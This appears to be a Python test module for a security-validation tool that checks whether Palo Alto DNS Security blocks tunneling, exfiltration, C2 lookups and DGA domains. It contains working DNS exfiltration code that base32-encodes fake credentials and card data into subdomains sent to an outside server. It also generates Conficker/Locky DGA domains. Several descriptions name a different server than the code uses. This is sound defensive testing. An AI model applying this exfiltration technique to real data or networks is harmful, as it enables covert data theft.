"""
Advanced DNS Security engine tests.

Approach: use PUBLIC infrastructure + PA's own sinkhole detection.
No private callback server needed — PA's DNS Security detects PATTERNS:
  - Tunneling: long base32-encoded subdomains (iodine/dnscat2)
  - Exfiltration: encoded data in DNS labels
  - C2: known malicious domain reputation
  - DGA: algorithmic domain generation patterns

Result logic:
  BLOCKED       — Query resolved to PA sinkhole IP (definitive)
  LIKELY_BLOCKED — NXDOMAIN for a domain that should exist OR query timed out
  NOT_BLOCKED   — Query resolved to a real, non-sinkhole IP
  UNKNOWN       — Cannot determine (DGA domains may not exist regardless)
"""
import base64
import hashlib
import socket
import time

from app.tester import TestRunner
from app.utils import generate_conficker_dga, generate_locky_dga
import app.config as cfg

ENGINE = "dns_security"
LOG = "Monitor > Threat > DNS Security"

# Palo Alto Networks default sinkhole IPs
# PA DNS Security redirects blocked domains to these IPs
PA_SINKHOLE_IPS = {
    "72.5.65.111",
    "72.5.65.112",
    "0.0.0.0",
    "127.0.0.1",
    "192.0.2.1",   # TEST-NET (RFC 5737) used as sinkhole
}


def _session_id(prefix: str) -> str:
    return prefix + hashlib.md5(str(time.time()).encode()).hexdigest()[:8]


def _get_dns_server() -> str:
    """
    Find the DNS server GP pushed (e.g. 100.92.1.1) so queries go through
    the DNS Security proxy, not just as raw traffic to 8.8.8.8.

    When GP is connected, it pushes its own DNS server to the GP adapter.
    Queries to THAT server go through the DNS proxy → Prisma DNS Security.
    Queries to 8.8.8.8 go through the tunnel as raw traffic, bypassing the proxy.
    """
    import subprocess, re
    try:
        result = subprocess.run(
            ["ipconfig", "/all"], capture_output=True,
            text=True, encoding="utf-8", errors="replace", timeout=5
        )
        lines = result.stdout.split("\n")
        in_gp = False
        for line in lines:
            # Detect GlobalProtect adapter section
            if any(x.lower() in line.lower() for x in ["GlobalProtect", "PANGPS", "PanGPS", "gpvpn", "PA Virtual", "Palo Alto"]):
                in_gp = True
            if in_gp and "DNS Servers" in line:
                # Extract first IPv4 address that is not loopback
                m = re.search(r"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})", line)
                if m:
                    ip = m.group(1)
                    if not ip.startswith("127") and ip != "0.0.0.0":
                        return ip
            # Also scan next lines for continuation of DNS server list
            if in_gp and re.match(r"^\s+(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})", line):
                m = re.search(r"(\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3})", line)
                if m and not m.group(1).startswith("127"):
                    return m.group(1)
    except Exception:
        pass
    # Fallback: 8.8.8.8 — goes through tunnel but only as raw traffic, not DNS proxy
    return "8.8.8.8"


def _dns_query(domain: str, timeout: float = 5.0) -> dict:
    """
    Send DNS A query via raw IPv4 socket to the GP-pushed DNS server.
    Queries to the GP DNS server go through the DNS Security proxy.
    Completely bypasses ::1 which does NOT go through GP.
    """
    start = time.monotonic()
    nameserver = _get_dns_server()

    # Build minimal DNS A-query packet
    tx_id = b"\xab\xcd"
    flags = b"\x01\x00"
    header = tx_id + flags + b"\x00\x01\x00\x00\x00\x00\x00\x00"
    qname = b""
    for label in domain.rstrip(".").split("."):
        encoded = label.encode("ascii", errors="replace")
        qname += bytes([len(encoded)]) + encoded
    qname += b"\x00"
    question = qname + b"\x00\x01\x00\x01"
    pkt = header + question

    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    s.settimeout(timeout)
    try:
        s.sendto(pkt, (nameserver, 53))
        response, _ = s.recvfrom(4096)
        duration = int((time.monotonic() - start) * 1000)
        ips = _parse_a_records(response)
        return {"ips": ips, "error": None, "duration_ms": duration, "nameserver": nameserver}
    except socket.timeout:
        return {"ips": [], "error": "timeout", "duration_ms": int((time.monotonic()-start)*1000), "nameserver": nameserver}
    except Exception as e:
        return {"ips": [], "error": str(e), "duration_ms": int((time.monotonic()-start)*1000), "nameserver": nameserver}
    finally:
        s.close()


def _parse_a_records(data: bytes) -> list:
    if len(data) < 12:
        return []
    ancount = (data[6] << 8) | data[7]
    if ancount == 0:
        return []
    pos = 12
    while pos < len(data):
        if data[pos] == 0: pos += 1; break
        elif (data[pos] & 0xC0) == 0xC0: pos += 2; break
        else: pos += data[pos] + 1
    pos += 4
    ips = []
    for _ in range(min(ancount, 10)):
        if pos >= len(data): break
        if (data[pos] & 0xC0) == 0xC0: pos += 2
        else:
            while pos < len(data) and data[pos] != 0: pos += data[pos] + 1
            pos += 1
        if pos + 10 > len(data): break
        rtype = (data[pos] << 8) | data[pos+1]
        rdlen = (data[pos+8] << 8) | data[pos+9]
        pos += 10
        if rtype == 1 and rdlen == 4 and pos + 4 <= len(data):
            ips.append(".".join(str(data[pos+i]) for i in range(4)))
        pos += rdlen
    return ips


def _classify(ips: list, error: str, known_live: bool = False) -> str:
    """Classify DNS result as BLOCKED / LIKELY_BLOCKED / NOT_BLOCKED / UNKNOWN."""
    extra_sinkholes = cfg.all_sinkhole_ips(cfg.load())
    all_sinkholes = PA_SINKHOLE_IPS | extra_sinkholes
    if ips and any(ip in all_sinkholes for ip in ips):
        return "BLOCKED"
    if ips:
        return "NOT_BLOCKED"
    if error == "timeout" and known_live:
        return "LIKELY_BLOCKED"
    if not ips and known_live:
        return "LIKELY_BLOCKED"
    return "UNKNOWN"


# ---------------------------------------------------------------------------
# Tests
# ---------------------------------------------------------------------------

PAPT_SERVER_IP = "51.16.31.120"   # PAPT server IP — DNS returns this if NOT blocked


async def dns_tunneling(runner: TestRunner) -> dict:
    """
    DNS Tunneling — sends base32-encoded iodine-protocol queries to tunnel.papt.shop.
    The PAPT DNS server responds to ANY subdomain query with its own IP (51.16.31.120).

    Result logic (no callback server needed):
      Resolves to 51.16.31.120    → NOT_BLOCKED (query reached PAPT DNS, Prisma missed it)
      Resolves to PA sinkhole IP  → BLOCKED (DNS Security sinkheled the tunnel pattern)
      NXDOMAIN / timeout          → LIKELY_BLOCKED (query was intercepted before reaching server)
    """
    start = time.monotonic()
    payloads = [
        b"CMD=get_credentials&TARGET=192.168.0.0/24",
        b"EXFIL=CREDITCARD:4532015112830366",
        b"SESSIONID=PAPT-TUNNEL-TEST-001",
    ]
    results = []
    for payload in payloads:
        encoded = base64.b32encode(payload).decode().lower().rstrip("=")
        labels = [encoded[i:i+40] for i in range(0, min(len(encoded), 80), 40)]
        domain = ".".join(labels) + ".tunnel.papt.shop"
        r = _dns_query(domain[:253], timeout=5.0)

        if r["ips"] and PAPT_SERVER_IP in r["ips"]:
            verdict = "NOT_BLOCKED"
        else:
            verdict = _classify(r["ips"], r.get("error") or "", known_live=True)
        results.append({"domain": domain[:60]+"...", "verdict": verdict, "ips": r["ips"]})

    duration = int((time.monotonic() - start) * 1000)
    blocked     = sum(1 for x in results if x["verdict"] in ("BLOCKED","LIKELY_BLOCKED"))
    not_blocked = sum(1 for x in results if x["verdict"] == "NOT_BLOCKED")

    if not_blocked > 0:
        status, details = "NOT_BLOCKED", (
            f"{not_blocked}/3 tunnel queries reached PAPT DNS server (got {PAPT_SERVER_IP}). "
            "DNS Security did NOT detect the iodine base32 tunneling pattern. "
            "Ensure Advanced DNS Security subscription is active and profile action is set to Block."
        )
    elif blocked >= 2:
        status, details = "BLOCKED", (
            f"{blocked}/3 tunnel queries were blocked — DNS Security detected the base32 subdomain "
            "tunneling pattern and sinkheled/blocked the queries before they reached the PAPT server."
        )
    elif blocked >= 1:
        status, details = "LIKELY_BLOCKED", f"{blocked}/3 tunnel queries blocked. Check DNS Security logs."
    else:
        status, details = "UNKNOWN", (
            "All queries timed out or returned unexpected results. "
            "Confirm raw DNS (8.8.8.8:53) goes through GP tunnel."
        )

    return {
        "verdict": status, "confidence": "HIGH",
        "details": details,
        "evidence": {"engine": "Advanced DNS Security", "queries": results},
        "duration_ms": duration,
    }


async def dns_c2_lookup(runner: TestRunner) -> dict:
    """
    C2 domain resolution — known malicious domains in PA's DNS Security feed.
    malware.wicar.org is confirmed live. BLOCKED = PA sinkholes or blocks it.
    """
    domains = [
        ("malware.wicar.org", True),   # WICAR — confirmed live, in PA feeds
        ("daveop-team.myftp.org", True),  # Documented botnet C2
    ]
    start = time.monotonic()
    blocked = 0
    details_parts = []
    response_html = None

    for domain, known_live in domains:
        r = _dns_query(domain, timeout=5.0)
        verdict = _classify(r["ips"], r.get("error",""), known_live=known_live)
        details_parts.append(f"[{verdict}] {domain} → {r['ips'] or r.get('error','')}")
        if verdict in ("BLOCKED", "LIKELY_BLOCKED"):
            blocked += 1
        if verdict == "NOT_BLOCKED" and r["ips"]:
            # Also try HTTP to capture block page
            http_r = await runner.run_http_test(f"http://{domain}/", timeout=6.0)
            if http_r["verdict"] == "BLOCKED":
                blocked += 1
                response_html = http_r.get("response_html")
                details_parts[-1] += " → HTTP also blocked (URL Filtering)"

    duration = int((time.monotonic() - start) * 1000)
    return {
        "verdict": "BLOCKED" if blocked >= 1 else "NOT_BLOCKED",
        "confidence": "HIGH" if blocked >= 1 else "MEDIUM",
        "details": "\n".join(details_parts),
        "response_html": response_html,
        "duration_ms": duration,
        "evidence": {"engine": "Advanced DNS Security"},
    }


async def dns_exfiltration(runner: TestRunner) -> dict:
    """
    DNS data exfiltration — encodes credit card data as base32 subdomains.
    Sends to t1.bl.2242.de (live iodine server). PA must detect the encoded data pattern.
    """
    start = time.monotonic()
    fake_cc = "CC=4532015112830366&EXP=12/26&CVV=123&ACCT=john.doe@example.com"
    encoded = base64.b32encode(fake_cc.encode()).decode().lower().rstrip("=")
    domain = f"{encoded[:40]}.tunnel.papt.shop"

    r = _dns_query(domain[:253], timeout=5.0)
    if r["ips"] and PAPT_SERVER_IP in r["ips"]:
        verdict = "NOT_BLOCKED"
    else:
        verdict = _classify(r["ips"], r.get("error") or "", known_live=True)
    duration = int((time.monotonic() - start) * 1000)

    if verdict == "NOT_BLOCKED":
        details = (
            f"DNS exfiltration query reached t1.bl.2242.de (IPs: {r['ips']}). "
            "DNS Security did not detect the base32-encoded credit card data in subdomains. "
            "Enable Advanced DNS Security and ensure action is set to Block."
        )
    elif verdict == "LIKELY_BLOCKED":
        details = (
            "DNS exfiltration query failed for a live domain — DNS Security likely blocked it. "
            "Check Monitor → Threat → DNS Security for a matching event."
        )
    else:
        details = f"Query result: {r['ips'] or r.get('error','')}. Check DNS Security logs."

    return {
        "verdict": verdict, "confidence": "MEDIUM",
        "details": details,
        "evidence": {"engine": "Advanced DNS Security"},
        "duration_ms": duration,
    }


async def dns_dga(runner: TestRunner) -> dict:
    """
    DGA — Conficker-A generated domains. BLOCKED only if PA sinkholes to known IP.
    UNKNOWN is expected (most DGA domains don't exist regardless of Prisma).
    """
    start = time.monotonic()
    domains = generate_conficker_dga()[:3] + generate_locky_dga()[:2]
    sinkholed = []
    not_blocked = []

    for domain in domains:
        r = _dns_query(domain, timeout=4.0)
        v = _classify(r["ips"], r.get("error",""), known_live=False)
        if v == "BLOCKED":
            sinkholed.append(f"{domain} → {r['ips']}")
        elif v == "NOT_BLOCKED":
            not_blocked.append(f"{domain} → {r['ips']}")

    duration = int((time.monotonic() - start) * 1000)
    if sinkholed:
        return {"verdict": "BLOCKED", "confidence": "HIGH",
                "details": f"DGA domains sinkheled to PA sinkhole IP: {sinkholed}",
                "evidence": {"engine": "Advanced DNS Security"}, "duration_ms": duration}
    if not_blocked:
        return {"verdict": "NOT_BLOCKED", "confidence": "HIGH",
                "details": f"DGA domains resolved: {not_blocked}. DNS Security did not detect DGA pattern.",
                "evidence": {}, "duration_ms": duration}
    return {"verdict": "UNKNOWN", "confidence": "LOW",
            "details": (
                "DGA domains returned NXDOMAIN — this is expected (they're rarely registered). "
                "BLOCKED is only shown if PA sinkholes to its configured sinkhole IP. "
                "Check Monitor → Threat → DNS Security for DGA detection events."
            ),
            "evidence": {}, "duration_ms": duration}


async def dns_sinkhole_verify(runner: TestRunner) -> dict:
    """
    Sinkhole verification — queries a known malicious domain and checks if
    PA sinkholes it to 72.5.65.111. If sinkholed: DNS Security is active.
    """
    start = time.monotonic()
    r = _dns_query("malware.wicar.org", timeout=5.0)
    sinkhole_ip = cfg.load().get("sinkhole_ip", "72.5.65.111")
    duration = int((time.monotonic() - start) * 1000)

    if r["ips"] and sinkhole_ip in r["ips"]:
        return {"verdict": "BLOCKED", "confidence": "HIGH",
                "details": f"malware.wicar.org sinkheled to {sinkhole_ip} — DNS Security sinkhole is active.",
                "evidence": {"engine": "Advanced DNS Security", "sinkhole_ip": sinkhole_ip},
                "duration_ms": duration}
    if r["ips"]:
        return {"verdict": "NOT_BLOCKED", "confidence": "HIGH",
                "details": f"malware.wicar.org resolved to {r['ips']} (not the PA sinkhole {sinkhole_ip}). DNS Security sinkhole is not intercepting this domain.",
                "duration_ms": duration, "evidence": {}}
    return {"verdict": "UNKNOWN", "confidence": "LOW",
            "details": f"NXDOMAIN or timeout. If Prisma is active, check Monitor → Threat → DNS Security. Confirm sinkhole IP is {sinkhole_ip}.",
            "duration_ms": duration, "evidence": {}}


TESTS = {
    "dns_tunneling": {
        "name": "DNS Tunneling (iodine — t1.bl.2242.de)",
        "description": "Real base32-encoded DNS tunnel queries to t1.bl.2242.de (iodine's public test server). PA detects the pattern, not the destination.",
        "attack_detail": "Sends actual iodine-protocol DNS tunnel queries — base32-encoded payloads split into 40-char subdomain labels. t1.bl.2242.de is maintained by iodine's creator as a public tunnel server. NOT_BLOCKED means queries reached it; PA did not detect the tunneling pattern.",
        "attacker_goal": "Exfiltrate data or run C2 through corporate DNS, bypassing firewall rules that only block HTTP.",
        "what_prisma_does": "Advanced DNS Security uses ML to detect base32 encoding patterns in subdomain labels regardless of destination domain.",
        "fn": dns_tunneling, "severity": "CRITICAL",
        "log_location": LOG, "expected_threat_name": "DNS Tunneling",
        "mitre_id": "T1048.003", "mitre_name": "Exfiltration Over Alternative Protocol: DNS",
    },
    "dns_c2_lookup": {
        "name": "C2 Domain Resolution (malware.wicar.org)",
        "description": "Resolves known malware/C2 domains confirmed in PA's threat feed.",
        "attack_detail": "malware.wicar.org is a live domain maintained for security testing and confirmed in PA's DNS Security threat intelligence. BLOCKED = PA sinkholes or blocks it.",
        "attacker_goal": "Establish C2 channel via a known malware domain.",
        "what_prisma_does": "DNS Security sinkholes known malicious domains. URL Filtering blocks HTTP.",
        "fn": dns_c2_lookup, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "C2 / Malware Domain",
        "mitre_id": "T1071.004", "mitre_name": "Application Layer Protocol: DNS",
    },
    "dns_exfiltration": {
        "name": "DNS Data Exfiltration (CC data in subdomains)",
        "description": "Encodes fake credit card data as base32 subdomains sent to t1.bl.2242.de.",
        "attack_detail": "Encodes fake CC data (Luhn-valid test number) as base32 in DNS subdomain labels. This is exactly how attackers exfiltrate data via DNS. PA must detect the encoding pattern.",
        "attacker_goal": "Exfiltrate sensitive data via DNS, bypassing DLP that only inspects HTTP.",
        "what_prisma_does": "Advanced DNS Security detects high-entropy encoded data in subdomain labels.",
        "fn": dns_exfiltration, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "DNS Data Exfiltration",
        "mitre_id": "T1048.003", "mitre_name": "Exfiltration Over Alternative Protocol: DNS",
    },
    "dns_dga": {
        "name": "DGA — Conficker-A + Locky Domains",
        "description": "DGA domains for today. BLOCKED only if PA sinkholes to configured sinkhole IP.",
        "attack_detail": "Generates Conficker-A and Locky ransomware DGA domains for today's date. PA DNS Security uses ML to detect DGA algorithmic patterns.",
        "attacker_goal": "Contact C2 via algorithmically-generated domains that are hard to pre-block.",
        "what_prisma_does": "DNS Security ML models detect DGA patterns and sinkhole/block the queries.",
        "fn": dns_dga, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "DGA:Conficker / DGA:Locky",
        "mitre_id": "T1568.002", "mitre_name": "Dynamic Resolution: Domain Generation Algorithms",
    },
    "dns_sinkhole_verify": {
        "name": "DNS Sinkhole Verification",
        "description": "Checks if malware.wicar.org is sinkheled to PA's sinkhole IP — proves DNS Security sinkhole is active.",
        "attack_detail": "Resolves malware.wicar.org and checks if the response IP matches the PA sinkhole. This is the clearest proof that DNS Security is actively intercepting malicious domains.",
        "attacker_goal": "Connect to known malware host.",
        "what_prisma_does": "DNS Security redirects known malicious domains to the sinkhole IP, preventing connection to actual C2.",
        "fn": dns_sinkhole_verify, "severity": "HIGH",
        "log_location": LOG, "expected_threat_name": "DNS Security Sinkhole",
        "mitre_id": "T1071.004", "mitre_name": "Application Layer Protocol: DNS",
    },
}
